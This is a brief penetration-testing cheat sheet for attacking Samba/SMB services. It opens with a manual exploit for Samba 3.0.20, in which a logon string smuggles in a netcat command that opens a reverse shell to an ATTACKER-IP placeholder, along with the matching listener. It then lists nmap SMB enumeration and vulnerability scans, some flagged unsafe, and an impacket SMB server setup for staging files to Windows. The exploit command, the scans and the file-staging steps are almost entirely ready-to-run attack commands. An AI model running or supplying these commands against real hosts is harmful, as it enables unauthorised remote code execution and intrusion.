### SAMBA

**//////////////////////////////////SAMBA 3.0.20 Manual Exploit////////////////////////////////////////**

`nmap -T4 -sS -sC -Pn -A --script smb-vuln* ip`

**Log in anonymous:**

**Connect to client without user name or password:**

`smbclient //ip/tmp`

**Spin shell after logging in anonymous**

logon "./=`nohup nc -e /bin/sh ATTACKER-IP ATTACKER-PORT"

**from attacker listen on port coming form samba:**

`nc -nlvp 4444`


///////////////////////////////////////////////////////////////////////////////////////////////////////////////////


**//////////////////////////////////NMAP SMB SCRIPTSt////////////////////////////////////////**

**#SMB Users and share Scan**

nmap -p 445 -vv --script=smb-enum-shares.nse,smb-enum-users.nse ip

**#SMB Vulnerability Scan**

* `nmap -p 445 -vv --script=smb-vuln-cve2009-3103.nse,smb-vuln-ms06-025.nse,smb-vuln-ms07-029.nse,smb-vuln-ms08-067.nse,smb-vuln-ms10-054.nse,smb-vuln-ms10-061.nse,smb-vuln-ms17-010.nse ip`
* `nmap –script smb-check-vulns.nse –script-args=unsafe=1 -p445 ip`
* `nmap --script=smb-check-vulns.nse x.x.x.x`










**Create a SMB Server**

**in kali hosting a smb server**

 impacket-smbserver ShareFolder `pwd`

**In windows**

New-PSDrive -Name "Followme" -PSProvider "FileSystem" -Root "\\ip\ShareFolder"